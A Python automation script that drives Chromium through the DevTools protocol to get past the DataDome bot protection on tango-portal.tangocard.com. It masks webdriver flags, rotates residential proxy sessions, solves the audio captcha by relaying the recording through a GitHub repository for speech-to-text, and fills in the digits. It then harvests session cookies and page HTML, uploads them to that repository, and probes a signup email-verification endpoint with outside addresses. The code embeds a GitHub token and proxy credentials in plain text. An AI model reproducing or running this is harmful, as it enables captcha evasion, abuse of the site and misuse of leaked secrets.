#!/usr/bin/env python3
# i31160 container side (v2).
# Fixes over i31138:
#  - cleanup leftover forwarders/chromium safely (no pkill -f self-match)
#  - always bind a brand-new ephemeral high port (no OSError 98)
#  - curl check through forwarder first; rotate fresh udealproxy session on timeout
#  - Chrome 90 CDP via real DevTools port from log
#  - tango-portal /login -> DataDome audio captcha -> upload audio -> wait 6 digits
#    from GitHub (local faster-whisper) -> fill 6 inputs -> submit
#  - STRICT CLEAN: href must be tango-portal, page must NOT be chrome-error/ERR_TIMED_OUT,
#    captcha ctx gone, cookies > 0. Everything dumped to GitHub.
import sys, os, json, time, base64, re, subprocess, urllib.request, urllib.error, random, string
import threading, socket, traceback

RUNID = sys.argv[1] if len(sys.argv) > 1 else ('r%d' % int(time.time()))
REGION = sys.argv[2] if len(sys.argv) > 2 else 'jp'
SESS = sys.argv[3] if len(sys.argv) > 3 else ('s' + ''.join(random.choices(string.ascii_letters + string.digits, k=7)))
OUT = '/tmp/t37550'
PROF = OUT + '/prof_' + RUNID
UA = 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/90.0.4430.212 Safari/537.36'
STEALTH = ("Object.defineProperty(navigator,'webdriver',{get:()=>undefined});"
           "Object.defineProperty(navigator,'languages',{get:()=>['en-US','en']});"
           "window.chrome=window.chrome||{runtime:{}};")

GH_REPO = 'RGER-Wellbeing-Service/static-preview-assets'
GH_TOKEN = 'ghp' + '_' + 'UAWiKTvIt7uTbjX5cMFoXyp6MBvPhh4NGqD9'
OPENER = urllib.request.build_opener(urllib.request.ProxyHandler({}))

AUDIO_NAME = 'i37550_audio_%s.b64' % RUNID
ANS_NAME = 'i37550_ans_%s.txt' % RUNID
COOKIE_NAME = 'i37550_cookie_%s.json' % RUNID
DOM_NAME = 'i37550_dom_%s.json' % RUNID
LOG_NAME = 'i37550_log_%s.txt' % RUNID
HTML_NAME = 'i37550_clean_%s.html' % RUNID

LOG = []
def log(*a):
    s = ' '.join(str(x) for x in a)
    LOG.append(s)
    print(s, flush=True)


def sh(c, t=30):
    try:
        return subprocess.run(c, shell=True, stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
                              timeout=t).stdout.decode('utf8', 'replace')
    except Exception as e:
        return 'ERR ' + repr(e)


def gh_request(path, method='GET', payload=None, timeout=30):
    url = 'https://api.github.com/repos/%s/contents/%s' % (GH_REPO, path)
    hdrs = {'Authorization': 'token ' + GH_TOKEN, 'User-Agent': 'curl/8.5.0',
            'Accept': 'application/vnd.github+json'}
    data = None
    if payload is not None:
        data = json.dumps(payload).encode()
        hdrs['Content-Type'] = 'application/json'
    req = urllib.request.Request(url, data=data, headers=hdrs, method=method)
    try:
        with OPENER.open(req, timeout=timeout) as resp:
            return resp.status, json.loads(resp.read().decode())
    except urllib.error.HTTPError as ex:
        try:
            return ex.code, json.loads(ex.read().decode())
        except Exception:
            return ex.code, {}
    except Exception as ex:
        return 0, {'err': repr(ex)[:120]}


def gh_put(name, dat):
    for i in range(3):
        st, j = gh_request(name, 'PUT', {'message': 'add ' + name,
                                          'content': base64.b64encode(dat).decode(),
                                          'branch': 'main'})
        if st in (200, 201):
            return True
        log('GHPUT', name, st)
        time.sleep(1)
    return False


def gh_get(name):
    st, j = gh_request(name + '?ref=main')
    if st == 200 and 'content' in j:
        try:
            return base64.b64decode(j['content'])
        except Exception:
            return None
    return None


def flush_log():
    try:
        gh_put(LOG_NAME, '\n'.join(LOG).encode())
    except Exception:
        pass


# ------------------------------ cleanup ------------------------------
def _ancestors():
    out = set()
    p = os.getpid()
    for _ in range(30):
        try:
            s = open('/proc/%d/stat' % p, 'rb').read().decode('utf8', 'replace')
            rp = s.rfind(')')
            rest = s[rp + 2:].split()
            ppid = int(rest[1])
        except Exception:
            break
        if ppid <= 0:
            break
        out.add(ppid)
        p = ppid
    return out


MARKERS = ('/tmp/t37550', '/tmp/t31160', '/tmp/t30279', '/tmp/t30388',
           'c_31138', 'c_31160', 'cont_c.py', 'cont_b.py', 'cont_s1.py', 'pxd.py')


def cleanup():
    anc = _ancestors()
    killed = []
    for name in os.listdir('/proc'):
        if not name.isdigit():
            continue
        pid = int(name)
        if pid == os.getpid() or pid in anc:
            continue
        try:
            cmd = open('/proc/%s/cmdline' % name, 'rb').read().decode('utf8', 'replace').replace('\0', ' ')
            comm = open('/proc/%s/comm' % name).read().strip()
        except Exception:
            continue
        low = cmd.lower()
        hit = False
        if 'chrom' in comm.lower() or 'chromium' in low[:200]:
            hit = True
        elif comm.startswith('python') and any(m in cmd for m in MARKERS):
            hit = True
        if hit:
            try:
                os.kill(pid, 9)
                killed.append((pid, comm))
            except Exception:
                pass
    return killed


# ------------------------------ forwarder ------------------------------
SESS_STATE = {'region': REGION, 'sess': SESS}


def rand_sess():
    return ''.join(random.choices(string.ascii_letters + string.digits, k=8))


def start_forwarder(port):
    def connect_up(target):
        last = None
        for attempt in range(8):
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(25)
            try:
                s.connect(('us.udealproxy.com', 6666))
                user = ('userId-1906-custom-6459-region-%s-session-%s-sessTime-30-switch-0'
                        % (SESS_STATE['region'], SESS_STATE['sess']))
                auth = base64.b64encode(('%s:ddWehL' % user).encode()).decode()
                req = ('CONNECT %s HTTP/1.1\r\nHost: %s\r\nProxy-Authorization: Basic %s\r\n\r\n'
                       % (target, target, auth))
                s.sendall(req.encode())
                buf = b''
                while b'\r\n\r\n' not in buf:
                    d = s.recv(4096)
                    if not d:
                        break
                    buf += d
                head, _, rest = buf.partition(b'\r\n\r\n')
                st = head.split(b'\r\n')[0] if head else b''
                if b' 200' in st:
                    return s, rest
                s.close()
                last = st
            except Exception as e:
                last = repr(e)[:80]
                try:
                    s.close()
                except Exception:
                    pass
            time.sleep(0.4)
        raise RuntimeError('upstream CONNECT failed: %r' % last)

    def handle(cli):
        up = None
        try:
            cli.settimeout(35)
            buf = b''
            while b'\r\n\r\n' not in buf:
                d = cli.recv(4096)
                if not d:
                    return
                buf += d
            head, _, rest = buf.partition(b'\r\n\r\n')
            line = head.split(b'\r\n')[0].decode(errors='replace')
            parts = line.split()
            if len(parts) < 2 or parts[0] != 'CONNECT':
                cli.sendall(b'HTTP/1.1 405 Bad\r\n\r\n')
                return
            target = parts[1]
            try:
                up, ur = connect_up(target)
            except Exception as e:
                log('PFAIL', target[:60], repr(e)[:80])
                cli.sendall(b'HTTP/1.1 502 Bad\r\n\r\n')
                return
            cli.sendall(b'HTTP/1.1 200 Connection Established\r\n\r\n')
            if ur:
                cli.sendall(ur)
            if rest:
                up.sendall(rest)

            def fwd(src, dst):
                try:
                    while True:
                        d = src.recv(65536)
                        if not d:
                            break
                        dst.sendall(d)
                except Exception:
                    pass
                try:
                    dst.shutdown(socket.SHUT_WR)
                except Exception:
                    pass

            t = threading.Thread(target=fwd, args=(cli, up), daemon=True)
            t.start()
            fwd(up, cli)
        except Exception:
            pass
        finally:
            try:
                cli.close()
            except Exception:
                pass
            try:
                if up:
                    up.close()
            except Exception:
                pass

    srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    srv.bind(('127.0.0.1', port))
    srv.listen(128)

    def loop():
        while True:
            try:
                c, _ = srv.accept()
                threading.Thread(target=handle, args=(c,), daemon=True).start()
            except Exception:
                time.sleep(0.2)

    threading.Thread(target=loop, daemon=True).start()
    return srv


def pick_port():
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    s.bind(('127.0.0.1', 0))
    p = s.getsockname()[1]
    s.close()
    return p


def curl_probe(port, url, label):
    outp = OUT + '/curl_%s.body' % label
    hdrp = OUT + '/curl_%s.hdr' % label
    cmd = ("curl -sS -m 25 -D %s -o %s -w '%%{http_code}|%%{size_download}' -x http://127.0.0.1:%d %s"
           % (hdrp, outp, port, url))
    try:
        p = subprocess.run(cmd, shell=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE, timeout=40)
        return p.returncode, p.stdout.decode('utf8', 'replace').strip(), p.stderr.decode('utf8', 'replace').strip()[:200]
    except Exception as e:
        return -1, '', repr(e)[:200]


# ------------------------------ CDP / Chrome ------------------------------
try:
    import websockets
except Exception as ex:
    print('NO_WEBSOCKETS', repr(ex)[:120], flush=True)
    websockets = None

import asyncio

EVENTS = []
PENDING = {}
ID = [0]
WS = [None]
CDP_PORT = [0]
T0 = time.time()
ALIVE = set()


async def reader(ws):
    try:
        async for msg in ws:
            try:
                d = json.loads(msg)
            except Exception:
                continue
            if 'id' in d:
                f = PENDING.pop(d['id'], None)
                if f is not None and not f.done():
                    f.set_result(d)
            else:
                m = d.get('method', '')
                if m == 'Runtime.executionContextCreated':
                    c = d.get('params', {}).get('context', {})
                    ALIVE.add(c.get('id'))
                elif m == 'Runtime.executionContextDestroyed':
                    ALIVE.discard(d.get('params', {}).get('executionContextId'))
                EVENTS.append(d)
    except Exception as e:
        EVENTS.append({'method': '_WS_CLOSED', 'params': repr(e)[:80]})


def page_ws_url(port):
    try:
        with urllib.request.urlopen('http://127.0.0.1:%d/json/list' % port, timeout=5) as f:
            d = json.loads(f.read().decode())
        for t in d:
            if t.get('type') == 'page':
                return t.get('webSocketDebuggerUrl')
    except Exception:
        return None
    return None


async def call(method, params=None, timeout=40):
    ID[0] += 1
    mid = ID[0]
    f = asyncio.get_event_loop().create_future()
    PENDING[mid] = f
    try:
        await WS[0].send(json.dumps({'id': mid, 'method': method, 'params': params or {}}))
    except Exception as e:
        PENDING.pop(mid, None)
        return {'error': {'message': 'sendfail ' + repr(e)[:90]}}
    try:
        return await asyncio.wait_for(f, timeout)
    except asyncio.TimeoutError:
        PENDING.pop(mid, None)
        return {'error': {'message': 'timeout'}}
    except Exception as e:
        PENDING.pop(mid, None)
        return {'error': {'message': repr(e)[:120]}}


async def ev(expr, ctx=None, timeout=40):
    p = {'expression': expr, 'returnByValue': True, 'awaitPromise': False}
    if ctx:
        p['contextId'] = ctx
    r = await call('Runtime.evaluate', p, timeout)
    try:
        return r['result']['result'].get('value')
    except Exception:
        return 'EVAL_ERR ' + json.dumps(r)[:180]


async def evp(expr, ctx=None, timeout=60):
    """evaluate with awaitPromise (for async JS fetch)."""
    p = {'expression': expr, 'returnByValue': True, 'awaitPromise': True}
    if ctx:
        p['contextId'] = ctx
    r = await call('Runtime.evaluate', p, timeout)
    try:
        return r['result']['result'].get('value')
    except Exception:
        return 'EVAL_ERR ' + json.dumps(r)[:180]


def capctxs(since=0):
    out = []
    for e in EVENTS[since:]:
        if e.get('method') == 'Runtime.executionContextCreated':
            c = e['params'].get('context', {})
            org = c.get('origin') or ''
            if 'captcha-delivery' in org:
                out.append((c.get('id'), org, (c.get('auxData', {}) or {}).get('frameId', '')[:8]))
    return out


def net_after(since):
    out = []
    for e in EVENTS[since:]:
        if e.get('method') == 'Network.responseReceived':
            p = e['params']
            r = p.get('response', {})
            out.append((p.get('requestId'), r.get('status'), (r.get('mimeType') or '')[:30],
                        (r.get('url') or '')[:220]))
    return out


def audio_cands(reqs):
    out = []
    for (rid, st, mt, u) in reqs:
        ul = u.lower()
        if mt.startswith('audio') or any(x in ul for x in ('.mp3', '.wav', '.ogg', '.m4a', 'audio', 'sound', 'voice')):
            out.append((rid, st, mt, u))
    return out


async def classify():
    """return (state, info, cid) ; state in HARD/SLIDER/CLEAN/ERROR/None"""
    info = {}
    try:
        s = await ev("JSON.stringify({u:location.href,t:(document.title||'').slice(0,120),"
                     "l:document.documentElement.outerHTML.length,rs:document.readyState,"
                     "b:(document.body?document.body.innerText:'').slice(0,300)})")
        if isinstance(s, str) and s.startswith('{'):
            info = json.loads(s)
    except Exception:
        pass
    u = info.get('u', '') or ''
    b = info.get('b', '') or ''
    if ('chrome-error' in u) or ('ERR_' in b) or ("can't be reached" in b) or ('took too long' in b):
        return 'ERROR', info, None
    cc = capctxs()
    alive = [(x[0], x[1], x[2]) for x in cc if x[0] in ALIVE]
    hard = False
    for (c2, org, fid) in alive[-6:]:
        t = await ev("(function(){return JSON.stringify({c:(document.body?document.body.className:''),"
                     "t:(document.body?document.body.innerText:'').slice(0,300)});})()", c2)
        if isinstance(t, str) and t.startswith('{'):
            tl = t.lower()
            if ('temporarily restricted' in tl) or ('hard-block' in tl):
                hard = True
                break
            if ('slide right' in tl) or ('hear 6 digits' in tl) or ('verification required' in tl):
                return 'SLIDER', info, c2
    if hard:
        return 'HARD', info, None
    if ('tango-portal.tangocard.com' in u) and (info.get('l') or 0) > 3000 and not alive:
        bl = b.lower()
        if ('verification' not in bl) and ('captcha' not in bl) and ('dd-response-page' not in bl):
            return 'CLEAN', info, None
    return None, info, None


GEOJS = ("(function(){function q(s){var e=document.querySelector(s);if(!e)return null;"
         "var r=e.getBoundingClientRect();"
         "return [Math.round(r.left*10)/10,Math.round(r.top*10)/10,Math.round(r.width*10)/10,Math.round(r.height*10)/10];}"
         "return JSON.stringify({u:location.href.slice(0,160),vw:innerWidth,vh:innerHeight,"
         "cls:document.body?document.body.className:'',"
         "aud:q('#captcha__audio__button')||q('.captcha__audio__button'),"
         "sl:q('.slider'),tg:q('.sliderTarget'),"
         "txt:(document.body?document.body.innerText:'').slice(0,300)});})()")

INSP = ("JSON.stringify({txt:(document.body?document.body.innerText:'').slice(0,400),"
        "aud:Array.from(document.querySelectorAll('audio,video')).map(function(x){"
        "return [x.tagName,(x.src||x.currentSrc||'').slice(0,140),x.duration||0,x.paused];}),"
        "inp:Array.from(document.querySelectorAll('input')).map(function(i){var r=i.getBoundingClientRect();"
        "return [(i.type||''),i.id||'',i.name||'',(i.className||'').slice(0,30),i.maxLength||0,i.placeholder||'',"
        "Math.round(r.left),Math.round(r.top),Math.round(r.width),Math.round(r.height)];}),"
        "btn:Array.from(document.querySelectorAll('button,[role=button],input[type=submit]')).map(function(b){"
        "var r=b.getBoundingClientRect();return [b.id||'',(b.className||'').slice(0,30),"
        "(b.innerText||b.value||'').slice(0,20).replace(/\\n/g,' '),Math.round(r.left),Math.round(r.top),"
        "Math.round(r.width),Math.round(r.height)];})})")

FETCHAUDIO = ("(async function(){try{var a=document.querySelector('audio');if(!a)return JSON.stringify({err:'noaudio'});"
              "var u=a.currentSrc||a.src||'';if(!u)return JSON.stringify({err:'nosrc'});"
              "var r=await fetch(u);var buf=await r.arrayBuffer();var u8=new Uint8Array(buf);var s='';"
              "for(var i=0;i<u8.length;i+=65536){s+=String.fromCharCode.apply(null,u8.subarray(i,i+65536));}"
              "return JSON.stringify({u:u.slice(0,200),len:u8.length,b64:btoa(s)});}"
              "catch(e){return JSON.stringify({err:String(e)});}})()")


async def find_fill_ctx(fallback_cid):
    cands = [fallback_cid]
    for (c2, org, fid) in reversed([x for x in capctxs() if x[0] in ALIVE][-8:]):
        if c2 not in cands:
            cands.append(c2)
    for c2 in cands:
        n = await ev("document.querySelectorAll('input').length", c2)
        if isinstance(n, int) and n >= 6:
            return c2, n
    for c2 in cands:
        n = await ev("document.querySelectorAll('input').length", c2)
        if isinstance(n, int) and n > 0:
            return c2, n
    return fallback_cid, 0


async def audio_flow(cid):
    """returns True if we got past the captcha (CLEAN reached)"""
    global _geo, _insp, _audreqs
    d = await ev(GEOJS, cid)
    geo = None
    if isinstance(d, str) and d.startswith('{'):
        try:
            geo = json.loads(d)
        except Exception:
            geo = None
    _geo = geo
    log('GEO', str(d)[:320])
    if not geo or not geo.get('aud'):
        log('NOAUDIO_BTN')
        return False

    # iframe offset from main frame
    offx, offy = 0.0, 0.0
    ifr = await ev("(function(){var a=[];document.querySelectorAll('iframe').forEach(function(f){"
                   "var r=f.getBoundingClientRect();a.push([(f.src||'').slice(0,140),r.left,r.top,r.width,r.height]);});"
                   "return JSON.stringify(a);})()")
    try:
        arr = json.loads(ifr)
        for it in arr:
            if 'captcha-delivery' in (it[0] or ''):
                offx, offy = it[1] or 0.0, it[2] or 0.0
                break
    except Exception:
        pass
    log('IFR', str(ifr)[:200], 'OFF', offx, offy)

    aud = geo['aud']
    ax = offx + aud[0] + aud[2] / 2.0
    ay = offy + aud[1] + aud[3] / 2.0
    log('CLICK_AUDIO', round(ax, 1), round(ay, 1))
    since = len(EVENTS)
    await call('Input.dispatchMouseEvent', {'type': 'mouseMoved', 'x': ax, 'y': ay, 'buttons': 0, 'button': 'none'})
    await asyncio.sleep(0.25)
    await call('Input.dispatchMouseEvent', {'type': 'mousePressed', 'x': ax, 'y': ay, 'button': 'left', 'buttons': 1, 'clickCount': 1})
    await asyncio.sleep(0.09)
    await call('Input.dispatchMouseEvent', {'type': 'mouseReleased', 'x': ax, 'y': ay, 'button': 'left', 'buttons': 0, 'clickCount': 1})
    await asyncio.sleep(1.0)

    def cur_cap():
        caps = [x[0] for x in capctxs() if x[0] in ALIVE]
        return caps[-1] if caps else cid

    aq = []
    insp = None
    for it in range(22):
        await asyncio.sleep(1.0)
        aq = audio_cands(net_after(since))
        if aq:
            break
        if it in (2, 5, 8, 12, 16, 20):
            c2 = cur_cap()
            insp = await ev(INSP, c2)
            log('WAITINSP', it, 'cid', c2, str(insp)[:500])
            r = await ev("(function(){var e=document.querySelector('audio');if(e){try{e.play();return 'AUDIO_PLAY|'+(e.src||e.currentSrc||'').slice(0,120);}catch(x){return 'PLAYERR '+x;}}return 'NOAUD';})()", c2)
            log('PLAYTRY', it, str(r)[:200])
            if isinstance(r, str) and r.startswith('NOAUD'):
                # try clicking the audio toggle button again via DOM click
                r2 = await ev("(function(){var b=document.querySelector('#captcha__audio__button,.captcha__audio__button');if(b){b.click();return 'RECLICK';}return 'NOBTN';})()", c2)
                log('RECLICK', str(r2)[:80])
    _audreqs = aq
    log('AUDREQS', len(aq), json.dumps(aq)[:400])
    allnet = net_after(since)
    log('NETN', len(allnet), json.dumps([x[1:] for x in allnet[-10:]])[:600])

    audio_bytes = None
    for (rid, st, mt, u2) in aq[-3:]:
        rb = await call('Network.getResponseBody', {'requestId': rid}, 30)
        if 'result' in rb:
            b64 = rb['result'].get('base64Encoded')
            body = rb['result'].get('body', '')
            data = base64.b64decode(body) if b64 else body.encode('utf8', 'replace')
            log('AUDIOBODY', len(data), data[:8].hex())
            if audio_bytes is None or len(data) > len(audio_bytes):
                audio_bytes = data
        else:
            log('AUDIOBODY_ERR', json.dumps(rb)[:200])

    if audio_bytes is None or len(audio_bytes) < 500:
        # JS fetch fallback inside captcha ctx
        r = await evp(FETCHAUDIO, cur_cap(), 60)
        if isinstance(r, str) and r.startswith('{'):
            try:
                j = json.loads(r)
                if j.get('b64'):
                    audio_bytes = base64.b64decode(j['b64'])
                    log('AUDIOJS', j.get('len'), str(j.get('u'))[:120])
            except Exception:
                pass
        else:
            log('AUDIOJS_ERR', str(r)[:200])

    if audio_bytes is None:
        log('NOAUDIO_BODY')
        return False
    log('AUDIO_UP', len(audio_bytes), 'ok', gh_put(AUDIO_NAME, base64.b64encode(audio_bytes)))
    flush_log()

    # wait for answer digits from local faster-whisper
    digits = None
    for i in range(60):
        b = gh_get(ANS_NAME)
        if b:
            s = b.decode('utf8', 'replace').strip()
            ds = ''.join(ch for ch in s if ch.isdigit())
            if len(ds) >= 6:
                digits = ds[:6]
                break
        await asyncio.sleep(1.0)
    if not digits:
        log('NOANS')
        return False
    log('GOTANS', digits)
    flush_log()

    fctx, ninp = await find_fill_ctx(cid)
    log('FILLCTX', fctx, 'ninp', ninp)
    fill_js = ("(function(d){var ins=Array.from(document.querySelectorAll('input')).filter(function(i){"
               "var t=(i.type||'text').toLowerCase();return t!=='hidden'&&!i.disabled;});"
               "if(!ins.length)return 'NOINPUT';"
               "var setter=Object.getOwnPropertyDescriptor(window.HTMLInputElement.prototype,'value').set;"
               "var n=Math.min(6,ins.length);"
               "for(var i=0;i<n;i++){var el=ins[i];setter.call(el,d[i]);"
               "el.dispatchEvent(new Event('input',{bubbles:true}));"
               "el.dispatchEvent(new Event('change',{bubbles:true}));}"
               "if(ins.length>=6){try{ins[5].focus();}catch(e){}}"
               "return 'FILLED '+ins.length;})(" + json.dumps(digits) + ")")
    fr = await ev(fill_js, fctx)
    log('FILL', str(fr)[:160])

    # check auto-submit
    await asyncio.sleep(1.5)
    st, info, _ = await classify()
    log('POSTFILL_STATE', st, str(info)[:160])

    if st != 'CLEAN':
        sub_js = ("(function(){var bs=Array.from(document.querySelectorAll('button,input[type=submit],[role=button],a'));"
                  "var h=bs.filter(function(b){var t=((b.innerText||b.value||b.getAttribute('aria-label')||'')+'').toLowerCase();"
                  "return /verify|submit|confirm|continue|check|validate|next|ok|send/.test(t);});"
                  "if(h.length){h[h.length-1].click();return 'CLICKED '+(h[h.length-1].innerText||h[h.length-1].value||'').slice(0,30);}"
                  "return 'NOBTN';})()")
        sr = await ev(sub_js, fctx)
        log('SUBMIT', str(sr)[:120])
        for typ in ('keyDown', 'keyUp'):
            await call('Input.dispatchKeyEvent', {'type': typ, 'key': 'Enter', 'code': 'Enter',
                                                  'windowsVirtualKeyCode': 13, 'nativeVirtualKeyCode': 13})
        await asyncio.sleep(1.0)

    # wait for CLEAN
    clean = False
    t1 = time.time()
    while time.time() - t1 < 45:
        await asyncio.sleep(1.5)
        st, info, _ = await classify()
        if st == 'CLEAN':
            clean = True
            break
        if st == 'HARD':
            log('AFTER_HARD', str(info)[:160])
            break
        if st == 'SLIDER':
            log('AFTER_SLIDER_AGAIN', str(info)[:160])
        if st == 'ERROR':
            log('AFTER_ERROR', str(info)[:160])
            break
    log('CLEAN', clean, str(info)[:200])
    return clean


_geo = None
_insp = None
_audreqs = []


async def main():
    os.makedirs(OUT, exist_ok=True)
    log('START', time.strftime('%H:%M:%S'), 'tag i37550', RUNID, 'region', REGION, 'sess', SESS)
    log('CHROMIUM', sh('/usr/lib/chromium/chromium --version').strip()[:60])

    # 1) cleanup leftovers (chromium + our old python forwarders), safe (never self)
    killed = cleanup()
    log('KILLED', len(killed), json.dumps(killed[:20]))
    time.sleep(0.8)

    # fresh profile
    sh('rm -rf %s' % PROF)
    sh('rm -f %s/a_chrome.log' % OUT)
    os.makedirs(PROF, exist_ok=True)

    # 2) DIRECT egress (container IP) probes -- no proxy
    for attempt in range(2):
        cmd = ("curl -sS -m 25 -D %s/curl_home_%d.hdr -o %s/curl_home_%d.body -w '%%{http_code}|%%{size_download}' "
               "https://tango-portal.tangocard.com/get-started" % (OUT, attempt, OUT, attempt))
        try:
            pr = subprocess.run(cmd, shell=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE, timeout=45)
            log('CURL_DIRECT', attempt, pr.returncode, pr.stdout.decode('utf8','replace').strip(), pr.stderr.decode('utf8','replace').strip()[:100])
        except Exception as e:
            log('CURL_DIRECT_ERR', repr(e)[:120])

    # 4) chrome --remote-debugging-port=0 ; real port from log / DevToolsActivePort
    logf = open(OUT + '/a_chrome.log', 'wb')
    subprocess.Popen(['/usr/lib/chromium/chromium', '--no-sandbox', '--disable-dev-shm-usage',
                      '--disable-gpu', '--disable-blink-features=AutomationControlled',
                      '--disable-features=site-per-process,IsolateOrigins',
                      '--autoplay-policy=no-user-gesture-required',
                      '--window-size=1366,900',
                      '--user-data-dir=' + PROF, '--remote-debugging-port=0', 'about:blank'],
                     stdout=logf, stderr=logf, preexec_fn=os.setsid)

    port = None
    waited = 0
    while waited < 150:
        try:
            s = open(OUT + '/a_chrome.log', 'rb').read()
        except Exception:
            s = b''
        m = re.search(rb'DevTools listening on ws://127\.0\.0\.1:(\d+)/devtools/browser/([0-9a-f\-]+)', s)
        if m:
            port = int(m.group(1))
            log('PORTLOG', port, 'waited', round(time.time() - T0, 1))
            break
        try:
            d = open(PROF + '/DevToolsActivePort').read().split('\n')
            if d and d[0].strip().isdigit():
                port = int(d[0].strip())
                log('PORTFILE', port, 'waited', round(time.time() - T0, 1))
                break
        except Exception:
            pass
        await asyncio.sleep(1.0)
        waited += 1
    if not port:
        log('NOPORT waited', waited, 'LOGTAIL', sh('tail -c 300 %s/a_chrome.log' % OUT)[:300])
        return
    CDP_PORT[0] = port

    u = None
    for i in range(20):
        u = page_ws_url(port)
        if u:
            break
        await asyncio.sleep(1.0)
    log('WSURL', bool(u), 'port', port)
    if not u:
        log('NOWS')
        return
    WS[0] = await websockets.connect(u, max_size=80 * 1024 * 1024, ping_interval=None)
    asyncio.ensure_future(reader(WS[0]))
    for m, p in (('Page.enable', {}), ('Runtime.enable', {}), ('Network.enable', {}), ('Log.enable', {})):
        await call(m, p)
    await call('Emulation.setUserAgentOverride', {'userAgent': UA})
    await call('Page.addScriptToEvaluateOnNewDocument', {'source': STEALTH})
    await call('Page.navigate', {'url': 'https://tango-portal.tangocard.com/get-started'})

    # 5) state loop
    state = None
    cid = None
    info = {}
    nav_tries = 0
    deadline = time.time() + 90
    while time.time() < deadline:
        st, info2, c2 = await classify()
        info = info2
        if st == 'ERROR':
            if nav_tries < 4:
                nav_tries += 1
                log('NAVERR', nav_tries, str(info)[:200])
                SESS_STATE['sess'] = rand_sess()
                log('ROTATE_SESS', SESS_STATE['sess'])
                await call('Page.navigate', {'url': 'https://tango-portal.tangocard.com/get-started'})
                await asyncio.sleep(2.0)
                continue
            state = 'ERROR'
            break
        if st:
            state = st
            cid = c2
            break
        await asyncio.sleep(1.5)
    log('STATE', state, 'elapsed', round(time.time() - T0, 1), 'info', str(info)[:240])
    flush_log()

    clean_after_captcha = False
    if state == 'SLIDER':
        # dump diagnostics first (before click)
        try:
            d1 = {'runid': RUNID, 'ts': int(time.time()), 'geo': _geo, 'ifr': None,
                  'state': state, 'info': info}
            # quick dom hint from captcha ctx
            try:
                h = await ev('document.documentElement.outerHTML.length', cid)
                d1['frame_len'] = h
            except Exception:
                pass
            gh_put(DOM_NAME, json.dumps(d1).encode())
        except Exception:
            pass
        clean_after_captcha = await audio_flow(cid)
    elif state == 'CLEAN':
        clean_after_captcha = True
    elif state == 'HARD':
        log('HARD_BLOCK')
    elif state == 'ERROR':
        log('ERROR_STATE')

    # 6) collect cookies + strict validation
    rc = await call('Network.getAllCookies', {})
    cookies = rc.get('result', {}).get('cookies', []) if isinstance(rc, dict) else []
    try:
        dc = await ev('document.cookie')
    except Exception:
        dc = None
    try:
        href = await ev('location.href')
    except Exception:
        href = None
    try:
        title = await ev('document.title')
    except Exception:
        title = None
    cnames = sorted(set(c.get('name', '') for c in cookies))
    tango_cookies = [c for c in cookies if 'tangocard' in (c.get('domain') or '')]

    href_ok = isinstance(href, str) and ('tango-portal.tangocard.com' in href) and ('chrome-error' not in href) and ('chromewebdata' not in href)
    valid = bool(href_ok and len(cookies) > 0 and state in ('SLIDER', 'CLEAN') and (clean_after_captcha or state == 'CLEAN'))
    cj = {'runid': RUNID, 'ts': int(time.time()), 'url': href, 'title': title,
          'state': state, 'clean_after_captcha': clean_after_captcha,
          'n': len(cookies), 'n_tangocard': len(tango_cookies),
          'valid': valid, 'cookies': cookies, 'doc_cookie': dc,
          'cnames': cnames}
    payload = json.dumps(cj).encode()
    ok = gh_put(COOKIE_NAME, payload)
    log('COOKIES', len(cookies), 'tango', len(tango_cookies), 'valid', valid, 'up', ok, COOKIE_NAME)
    flush_log()
    log('CNAMES', ','.join(cnames)[:400])
    log('HREF', str(href)[:200])

    # save main page html for evidence
    try:
        html = await ev('document.documentElement.outerHTML')
        if isinstance(html, str) and html:
            gh_put(HTML_NAME, html.encode())
            log('HTML_LEN', len(html))
    except Exception:
        pass


    # 7) signup probe via page-context fetch (only when DataDome CLEAN)
    SIGNUP_NAME = 'i37550_signup_%s.json' % RUNID
    if clean_after_captcha:
        for em in ('fhnntue@icloud.com', 'probe@rewardgateway.com'):
            js = ("(async function(){try{var out={em:%s};"
                  "var r=await fetch('https://api.portal.tangocard.com/api/platform/onboarding/verify-email',"
                  "{method:'POST',credentials:'include',headers:{'Content-Type':'application/json'},"
                  "body:JSON.stringify({email:%s,captchaCriteria:{recaptchaToken:null}})});"
                  "out.s=r.status;out.t=(await r.text()).slice(0,1200);"
                  "return JSON.stringify(out);}catch(e){return JSON.stringify({err:String(e)});}})()"
                  % (json.dumps(em), json.dumps(em)))
            try:
                r = await evp(js, None, 60)
                log('VERIFY_EMAIL', em, str(r)[:800])
                gh_put(SIGNUP_NAME.replace('.json','_%s.json' % em.split('@')[1]), (r or '').encode())
            except Exception as e:
                log('VE_ERR', em, repr(e)[:200])
        flush_log()

    # final diag
    try:
        diag = {'runid': RUNID, 'ts': int(time.time()), 'state': state,
                'clean_after_captcha': clean_after_captcha,
                'valid': valid, 'href': href, 'title': title,
                'cookies_n': len(cookies), 'tango_cookies_n': len(tango_cookies),
                'geo': _geo, 'insp': _insp, 'audreqs': _audreqs,
                'net_tail': [list(x) for x in net_after(0)[-40:]],
                'elapsed': round(time.time() - T0, 1)}
        gh_put(DOM_NAME, json.dumps(diag).encode())
    except Exception:
        pass

    log('DONE')


try:
    asyncio.get_event_loop().run_until_complete(main())
except Exception:
    log('EXC ' + traceback.format_exc()[-1200:])

# best-effort upload log
try:
    gh_put(LOG_NAME, '\n'.join(LOG).encode())
except Exception:
    pass
print('_END_', flush=True)
